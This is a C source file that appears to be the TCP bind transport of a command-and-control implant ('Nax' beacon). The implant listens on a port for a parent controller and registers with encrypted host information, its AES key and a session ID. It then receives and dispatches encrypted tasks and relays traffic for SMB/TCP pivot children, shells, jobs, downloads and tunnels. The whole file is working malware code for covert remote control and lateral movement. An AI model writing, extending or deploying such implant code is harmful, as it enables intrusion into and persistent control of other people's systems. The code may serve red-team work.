#include "Nax.h"
#include "Config.h"
#include "Transport.h"
#include "Pivot.h"

#if NAX_TRANSPORT_PROFILE == NAX_TRANSPORT_TCP

/* ========= [ TCP low-level I/O ] ========= */

FUNC static BOOL TcpSendAll( PNAX_INSTANCE Nax, UINT_PTR sock, const PBYTE data, UINT32 len ) {
    UINT32 sent = 0;
    while ( sent < len ) {
        INT n = Nax->Ws2.send( sock, (const char*)( data + sent ), (INT)( len - sent ), 0 );
        if ( n <= 0 ) return FALSE;
        sent += (UINT32)n;
    }
    return TRUE;
}

FUNC static BOOL TcpRecvAll( PNAX_INSTANCE Nax, UINT_PTR sock, PBYTE buf, UINT32 len ) {
    UINT32 got = 0;
    while ( got < len ) {
        INT n = Nax->Ws2.recv( sock, (char*)( buf + got ), (INT)( len - got ), 0 );
        if ( n <= 0 ) return FALSE;
        got += (UINT32)n;
    }
    return TRUE;
}

/* ========= [ TCP LP-framed I/O (exported for Pivot.c) ] ========= */

FUNC BOOL NaxTcpLpWrite( PNAX_INSTANCE Nax, UINT_PTR sock, const PBYTE data, UINT32 len ) {
    UINT32 hdr = len;
    if ( ! TcpSendAll( Nax, sock, (PBYTE)&hdr, 4 ) ) return FALSE;
    if ( len == 0 ) return TRUE;
    return TcpSendAll( Nax, sock, data, len );
}

FUNC BOOL NaxTcpLpRead( PNAX_INSTANCE Nax, UINT_PTR sock, PBYTE buf, UINT32 buf_cap, UINT32* out_len ) {
    UINT32 hdr = 0;
    if ( ! TcpRecvAll( Nax, sock, (PBYTE)&hdr, 4 ) ) return FALSE;
    if ( hdr == 0 || hdr > buf_cap ) return FALSE;
    if ( ! TcpRecvAll( Nax, sock, buf, hdr ) ) return FALSE;
    *out_len = hdr;
    return TRUE;
}

/* ========= [ TCP transport helpers ] ========= */

FUNC static BOOL TcpTunnelActive( PNAX_INSTANCE Nax ) {
    NAX_TUNNEL* t = Nax->TunnelHead;
    while ( t ) {
        if ( t->Mode == NAX_TUNNEL_MODE_TCP )
            return TRUE;
        t = t->Next;
    }
    return FALSE;
}

FUNC static BOOL TcpDoRegister( PNAX_INSTANCE Nax, PNAX_SYSINFO info,
                                PBYTE frame_buf, UINT32 frame_cap,
                                PBYTE env_buf,   UINT32 env_cap,
                                UINT_PTR sock ) {
    BYTE   reg_body[NAX_REG_BODY_BUF]; UINT32 reg_body_len = NAX_REG_BODY_BUF;
    if ( NaxBuildRegBody( Nax, info, reg_body, &reg_body_len ) != NAX_OK ) {
        NaxDbg( Nax, "TCP NaxBuildRegBody failed" );
        return FALSE;
    }

    UINT32 frame_len = frame_cap;
    if ( NaxFrameEncode( NAX_WIRE_REGISTER, reg_body, reg_body_len, frame_buf, &frame_len ) != NAX_OK ) {
        NaxDbg( Nax, "TCP NaxFrameEncode REGISTER failed" );
        return FALSE;
    }

    UINT32 env_len = env_cap;
    if ( NaxEncrypt( Nax, frame_buf, frame_len, env_buf, &env_len ) != NAX_OK ) {
        NaxDbg( Nax, "TCP NaxEncrypt REGISTER failed" );
        return FALSE;
    }

    UINT32 beatLen = 4 + 16 + ( NAX_SID_LEN - 1 ) + env_len;
    PBYTE  beatBuf = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, beatLen );
    if ( ! beatBuf ) return FALSE;

    *(UINT32*)beatBuf = Nax->Config.ListenerWm;
    MmCopy( beatBuf + 4, Nax->Config.AesKey, 16 );
    MmCopy( beatBuf + 20, Nax->SessionId, NAX_SID_LEN - 1 );
    MmCopy( beatBuf + 20 + ( NAX_SID_LEN - 1 ), env_buf, env_len );

    BOOL ok = NaxTcpLpWrite( Nax, sock, beatBuf, beatLen );
    Nax->Ntdll.RtlFreeHeap( Nax->Heap, 0, beatBuf );
    if ( ! ok ) NaxDbg( Nax, "TCP REGISTER write failed" );
    else        NaxDbg( Nax, "TCP REGISTER sent (%u bytes)", beatLen );
    return ok;
}

FUNC static BOOL TcpSendHeartbeat( PNAX_INSTANCE Nax,
                                    PBYTE frame_buf, UINT32 frame_cap,
                                    PBYTE env_buf,   UINT32 env_cap,
                                    UINT_PTR sock ) {
    UINT32 frame_len = frame_cap;
    if ( NaxBuildHeartbeat( frame_buf, &frame_len ) != NAX_OK ) return TRUE;
    UINT32 env_len = env_cap;
    if ( NaxEncrypt( Nax, frame_buf, frame_len, env_buf, &env_len ) != NAX_OK ) return TRUE;
    if ( ! NaxTcpLpWrite( Nax, sock, env_buf, env_len ) ) {
        NaxDbg( Nax, "TCP HEARTBEAT write failed" );
        return FALSE;
    }
    NaxDbg( Nax, "TCP HEARTBEAT sent" );
    return TRUE;
}

FUNC static BOOL TcpDispatchTasks( PNAX_INSTANCE Nax, PBYTE plain_buf, UINT32 plain_len,
                                   PBYTE result_buf, UINT32 result_cap,
                                   PBYTE frame_buf,  UINT32 frame_cap,
                                   PBYTE env_buf,    UINT32 env_cap,
                                   UINT_PTR sock ) {
    PBYTE  cursor    = plain_buf;
    UINT32 remaining = plain_len;

    while ( remaining >= NAX_FRAME_HDR ) {
        BYTE   ft = 0; PBYTE fb = NULL; UINT32 fbl = 0;
        if ( NaxFrameDecode( cursor, remaining, &ft, &fb, &fbl ) != NAX_OK ) break;

        UINT32 step = NAX_FRAME_HDR + fbl;
        if ( step > remaining ) break;
        cursor    += step;
        remaining -= step;

        if ( ft == NAX_WIRE_NO_TASKS ) break;
        if ( ft != NAX_WIRE_TASK )     continue;

        NAX_TASK task;
        if ( NaxDecodeTask( fb, fbl, &task ) != NAX_OK ) {
            NaxDbg( Nax, "[tcp-task] decode FAILED fbl=%u", fbl );
            continue;
        }
        NaxDbg( Nax, "[tcp-task] cmd=0x%02x id=0x%08x argsLen=%u", task.CmdId, task.TaskId, task.ArgsLen );

        UINT32 r_tid  = 0;
        BYTE   r_stat = 0;
        UINT32 r_len  = result_cap;
        if ( ! NaxDispatch( Nax, &task, &r_tid, &r_stat, result_buf, &r_len ) ) {
            NaxDbg( Nax, "[tcp-task] cmd=0x%02x: no result", task.CmdId );
            continue;
        }
        NaxDbg( Nax, "[tcp-task] cmd=0x%02x done: stat=0x%02x r_len=%u", task.CmdId, r_stat, r_len );

        if ( ! NaxSendResult( Nax, r_tid, r_stat, result_buf, r_len,
                              frame_buf, frame_cap, env_buf, env_cap, sock ) ) {
            NaxDbg( Nax, "[tcp-task] result write failed" );
            return FALSE;
        }
    }
    return TRUE;
}

FUNC static BOOL TcpHandleParentData( PNAX_INSTANCE Nax, UINT_PTR sock,
                                      PBYTE io_buf, UINT32 io_cap,
                                      PBYTE plain_buf,
                                      PBYTE result_buf, UINT32 result_cap,
                                      PBYTE frame_buf,  UINT32 frame_cap,
                                      PBYTE env_buf,    UINT32 env_cap ) {
    UINT32 msgLen = 0;
    if ( ! NaxTcpLpRead( Nax, sock, io_buf, io_cap, &msgLen ) ) {
        NaxDbg( Nax, "TCP LP read failed" );
        return FALSE;
    }

    UINT32 plain_len = io_cap;
    if ( NaxDecrypt( Nax, io_buf, msgLen, plain_buf, &plain_len ) != NAX_OK ) {
        NaxDbg( Nax, "TCP NaxDecrypt failed" );
        return TRUE;   /* bad packet — don't disconnect */
    }

    BOOL ok = TcpDispatchTasks( Nax, plain_buf, plain_len, result_buf, result_cap,
                                frame_buf, frame_cap, env_buf, env_cap, sock );

    Nax->Kernel32.Sleep( 300 );
    return ok;
}

/* ========= [ NaxTcpMain - child beacon TCP bind transport ] ========= */

FUNC VOID NaxTcpMain( PNAX_INSTANCE Nax ) {

    /* ---- init winsock ---- */
    if ( ! NaxEnsureWs2( Nax ) ) {
        NaxDbg( Nax, "NaxEnsureWs2 failed" );
        return;
    }

    /* ---- parse bind host and port from C2Url (format: "host:port") ---- */
    UINT16 bindPort = 0;
    UINT32 bindAddr = 0; /* INADDR_ANY */
    {
        const CHAR* s = Nax->Config.C2Url;
        const CHAR* colon = NULL;
        for ( const CHAR* p = s; *p; p++ )
            if ( *p == ':' ) colon = p;

        const CHAR* portStr = colon ? colon + 1 : s;
        UINT32 port = 0;
        while ( *portStr >= '0' && *portStr <= '9' ) {
            port = port * 10 + ( *portStr - '0' );
            portStr++;
        }
        if ( port == 0 || port > 65535 ) {
            NaxDbg( Nax, "TCP invalid port in C2Url: %s", Nax->Config.C2Url );
            return;
        }
        bindPort = (UINT16)port;

        /* Extract bind host from before the colon */
        if ( colon && colon > s ) {
            CHAR hostBuf[32];
            UINT32 hostLen = (UINT32)( colon - s );
            if ( hostLen >= sizeof( hostBuf ) )
                hostLen = sizeof( hostBuf ) - 1;
            for ( UINT32 i = 0; i < hostLen; i++ )
                hostBuf[i] = s[i];
            hostBuf[hostLen] = '\0';
            bindAddr = Nax->Ws2.inet_addr( hostBuf );
            if ( bindAddr == (UINT32)(~0) ) {
                NaxDbg( Nax, "TCP invalid bind host: %s", hostBuf );
                bindAddr = 0; /* fallback to INADDR_ANY */
            }
        }
    }
    NaxDbg( Nax, "TCP bind port: %u", bindPort );

    /* ---- create listen socket ---- */
    UINT_PTR listenSock = Nax->Ws2.socket( NAX_AF_INET, NAX_SOCK_STREAM, NAX_IPPROTO_TCP );
    if ( listenSock == (UINT_PTR)(~0) ) {
        NaxDbg( Nax, "TCP socket() failed" );
        return;
    }

    INT optval = 1;
    Nax->Ws2.setsockopt( listenSock, NAX_SOL_SOCKET, NAX_SO_REUSEADDR, (const char*)&optval, sizeof( optval ) );

    struct sockaddr_in sa;
    MmZero( &sa, sizeof( sa ) );
    sa.sin_family      = NAX_AF_INET;
    sa.sin_port        = Nax->Ws2.htons( bindPort );
    sa.sin_addr.s_addr = bindAddr;

    if ( Nax->Ws2.bind( listenSock, (struct sockaddr*)&sa, sizeof( sa ) ) != 0 ) {
        NaxDbg( Nax, "TCP bind() failed" );
        Nax->Ws2.closesocket( listenSock );
        return;
    }
    if ( Nax->Ws2.listen( listenSock, 1 ) != 0 ) {
        NaxDbg( Nax, "TCP listen() failed" );
        Nax->Ws2.closesocket( listenSock );
        return;
    }
    NaxDbg( Nax, "TCP listening on %s:%u", Nax->Config.C2Url, bindPort );

    /* ---- heap-allocate I/O buffers ---- */
    UINT32 IO_CAP     = NAX_IO_CAP;
    UINT32 RESULT_CAP = NAX_IO_CAP;
    UINT32 FRAME_CAP  = RESULT_CAP + 256;

    PBYTE io_buf     = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, IO_CAP );
    PBYTE plain_buf  = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, IO_CAP );
    PBYTE result_buf = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, RESULT_CAP );
    PBYTE frame_buf  = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, FRAME_CAP );
    PBYTE env_buf    = (PBYTE)Nax->Ntdll.RtlAllocateHeap( Nax->Heap, 0, FRAME_CAP );
    if ( ! io_buf || ! plain_buf || ! result_buf || ! frame_buf || ! env_buf ) {
        NaxDbg( Nax, "TCP heap alloc failed" );
        Nax->Ws2.closesocket( listenSock );
        return;
    }

    /* ---- session id ---- */
    BYTE raw[8];
    Nax->Bcrypt.BCryptGenRandom( NULL, raw, 8, BCRYPT_USE_SYSTEM_PREFERRED_RNG );
    NaxHexEncode( raw, 8, Nax->SessionId );
    NaxDbg( Nax, "TCP session: %s", Nax->SessionId );

    /* ======== outer loop — accept connections ======== */
    for ( ;; ) {
        NaxDbg( Nax, "TCP waiting for parent connection..." );

        struct sockaddr_in ca;
        INT caLen = sizeof( ca );
        UINT_PTR clientSock = Nax->Ws2.accept( listenSock, (struct sockaddr*)&ca, &caLen );
        if ( clientSock == (UINT_PTR)(~0) ) {
            NaxDbg( Nax, "TCP accept() failed" );
            Nax->Kernel32.Sleep( Nax->Config.SleepMs );
            continue;
        }
        NaxDbg( Nax, "TCP parent connected" );

        /* recv timeout — safety net for blocking reads */
        UINT32 rcvTimeout = 30000;
        Nax->Ws2.setsockopt( clientSock, NAX_SOL_SOCKET, NAX_SO_RCVTIMEO,
                              (const char*)&rcvTimeout, sizeof( rcvTimeout ) );

        /* gather fresh sysinfo per connection */
        NAX_SYSINFO info;
        NaxGatherSysInfo( Nax, &info );

        /* register with parent */
        if ( ! TcpDoRegister( Nax, &info, frame_buf, FRAME_CAP, env_buf, FRAME_CAP, clientSock ) ) {
            Nax->Ws2.closesocket( clientSock );
            NaxDbg( Nax, "TCP register failed, re-entering accept loop" );
            continue;
        }

        /* ---- create WSA event for socket readability ---- */
        HANDLE hSockEvent = Nax->Ws2.WSACreateEvent();
        if ( ! hSockEvent ) {
            Nax->Ws2.closesocket( clientSock );
            continue;
        }
        Nax->Ws2.WSAEventSelect( clientSock, hSockEvent, NAX_FD_READ | NAX_FD_CLOSE );

        /* ======== inner loop — task processing ======== */
        BOOL   sock_ok          = TRUE;
        BOOL   justSentOutput   = FALSE;
        UINT32 pivotPollCount   = 0;
        UINT64 lastActivityTick = 0;

        while ( sock_ok ) {

            /* arm pipe-based pivot child reads */
            NAX_PIVOT* _pv = Nax->PivotHead;
            while ( _pv ) {
                if ( _pv->Type == NAX_PIV_T_SMB )
                    NaxPostPivotHeaderRead( Nax, _pv );
                _pv = _pv->Next;
            }

            BOOL hasOutput = justSentOutput
                          || ( Nax->DownloadHead != NULL )
                          || ( Nax->JobHead != NULL )
                          || ( Nax->ShellHead != NULL );
            justSentOutput = FALSE;

            /* build wait handle array */
            HANDLE waitHandles[64];
            DWORD  handleCount = 0;
            waitHandles[handleCount++] = hSockEvent;        /* idx 0: parent socket */
            _pv = Nax->PivotHead;
            while ( _pv && handleCount < 64 ) {
                if ( _pv->Type == NAX_PIV_T_SMB && _pv->Async && _pv->Async->RdPending )
                    waitHandles[handleCount++] = _pv->Async->OvRead.hEvent;
                else if ( _pv->Type == NAX_PIV_T_TCP && _pv->SockEvent )
                    waitHandles[handleCount++] = _pv->SockEvent;
                _pv = _pv->Next;
            }
            if ( Nax->JobWakeEvent && handleCount < 64 )
                waitHandles[handleCount++] = Nax->JobWakeEvent;
            if ( Nax->TunnelEvent && handleCount < 64 )
                waitHandles[handleCount++] = Nax->TunnelEvent;

            DWORD wfmo_timeout;
            if ( hasOutput ) {
                wfmo_timeout = 0;
            } else if ( pivotPollCount > 0 ) {
                wfmo_timeout = 100;
                pivotPollCount--;
            } else if ( TcpTunnelActive( Nax ) ) {
                wfmo_timeout = 100;
            } else if ( lastActivityTick && ( Nax->Kernel32.GetTickCount64() - lastActivityTick ) < 5000 ) {
                wfmo_timeout = 100;
            } else {
                wfmo_timeout = INFINITE;
            }

            DWORD wait = Nax->Kernel32.WaitForMultipleObjects( handleCount, waitHandles, FALSE, wfmo_timeout );

            if ( wait == WAIT_OBJECT_0 ) {
                /* ---- socket event: query actual flags (FD_READ / FD_CLOSE) ---- */
                WSANETWORKEVENTS ne;
                MmZero( &ne, sizeof( ne ) );
                Nax->Ws2.WSAEnumNetworkEvents( clientSock, hSockEvent, &ne );

                /* switch socket to blocking for all I/O in this iteration */
                Nax->Ws2.WSAEventSelect( clientSock, hSockEvent, 0 );
                unsigned long blockMode = 0;
                Nax->Ws2.ioctlsocket( clientSock, NAX_FIONBIO, &blockMode );

                if ( ne.lNetworkEvents & NAX_FD_READ ) {
                    sock_ok = TcpHandleParentData( Nax, clientSock, io_buf, IO_CAP,
                                  plain_buf, result_buf, RESULT_CAP,
                                  frame_buf, FRAME_CAP, env_buf, FRAME_CAP );
                }

                if ( ne.lNetworkEvents & NAX_FD_CLOSE ) {
                    NaxDbg( Nax, "TCP parent sent FD_CLOSE" );
                    sock_ok = FALSE;
                }

            } else if ( wait == WAIT_TIMEOUT ||
                      ( wait > WAIT_OBJECT_0 && wait < WAIT_OBJECT_0 + handleCount ) ) {
                /* timeout or pivot/job/tunnel event — no heartbeats for bind child.
                 * switch to blocking so NaxRelayAll sends succeed. */
                Nax->Ws2.WSAEventSelect( clientSock, hSockEvent, 0 );
                unsigned long blockMode = 0;
                Nax->Ws2.ioctlsocket( clientSock, NAX_FIONBIO, &blockMode );
            } else {
                NaxDbg( Nax, "TCP WFMO unexpected: %u", wait );
                sock_ok = FALSE;
            }

            if ( ! sock_ok ) break;

            /* snapshot DataSent BEFORE NaxRelayAll clears it */
            BOOL anyPivotDataSent = FALSE;
            _pv = Nax->PivotHead;
            while ( _pv ) {
                if ( _pv->Type == NAX_PIV_T_SMB && _pv->Async && _pv->Async->DataSent )
                    anyPivotDataSent = TRUE;
                _pv = _pv->Next;
            }

            /* switch TCP pivot children to blocking for NaxRelayAll.
             * WSAEnumNetworkEvents resets the event (critical without
             * this the event stays signalled and WFMO spins forever*/
            _pv = Nax->PivotHead;
            while ( _pv ) {
                if ( _pv->Type == NAX_PIV_T_TCP && _pv->SockEvent ) {
                    WSANETWORKEVENTS _cne;
                    MmZero( &_cne, sizeof( _cne ) );
                    Nax->Ws2.WSAEnumNetworkEvents( (SOCKET)_pv->Sock, _pv->SockEvent, &_cne );
                    Nax->Ws2.WSAEventSelect( (SOCKET)_pv->Sock, _pv->SockEvent, 0 );
                    unsigned long bm = 0;
                    Nax->Ws2.ioctlsocket( (SOCKET)_pv->Sock, NAX_FIONBIO, &bm );
                }
                _pv = _pv->Next;
            }

            NAX_RELAY_CTX rctx;
            rctx.Sock           = clientSock;
            rctx.DataRelayed    = FALSE;
            rctx.TunnelRelayed  = FALSE;
            sock_ok = NaxRelayAll( Nax, result_buf, RESULT_CAP, frame_buf, FRAME_CAP, env_buf, FRAME_CAP, &rctx );

            /* re-arm socket events AFTER all blocking I/O completes */
            Nax->Ws2.WSAEventSelect( clientSock, hSockEvent, NAX_FD_READ | NAX_FD_CLOSE );
            _pv = Nax->PivotHead;
            while ( _pv ) {
                if ( _pv->Type == NAX_PIV_T_TCP && _pv->SockEvent )
                    Nax->Ws2.WSAEventSelect( (SOCKET)_pv->Sock, _pv->SockEvent, NAX_FD_READ | NAX_FD_CLOSE );
                _pv = _pv->Next;
            }

            if ( Nax->JobWakeEvent )
                Nax->Kernel32.ResetEvent( Nax->JobWakeEvent );
            if ( Nax->TunnelEvent && Nax->Ws2.WSAResetEvent )
                Nax->Ws2.WSAResetEvent( Nax->TunnelEvent );

            if ( anyPivotDataSent || rctx.DataRelayed || rctx.TunnelRelayed )
                justSentOutput = TRUE;
            if ( justSentOutput ) {
                pivotPollCount   = 5;
                lastActivityTick = Nax->Kernel32.GetTickCount64();
            }
        }

        Nax->Ws2.WSACloseEvent( hSockEvent );
        Nax->Ws2.closesocket( clientSock );
        NaxDbg( Nax, "TCP parent disconnected, re-entering accept loop" );
    }
}

#else /* non-TCP builds — NaxTcpMain is dead code but declared in Transport.h */

FUNC VOID NaxTcpMain( PNAX_INSTANCE Nax ) { (void)Nax; }

#endif /* NAX_TRANSPORT_TCP */

/* ========= [ NaxTcpPost stub — satisfies linker for non-TCP builds ] ========= */

FUNC INT NaxTcpPost( PNAX_INSTANCE Nax, const PWCHAR url_w, const PCHAR sid,
                     const PBYTE body, UINT32 body_len,
                     PBYTE resp_buf, UINT32* resp_len ) {
    return NAX_ERR_INVAL;
}
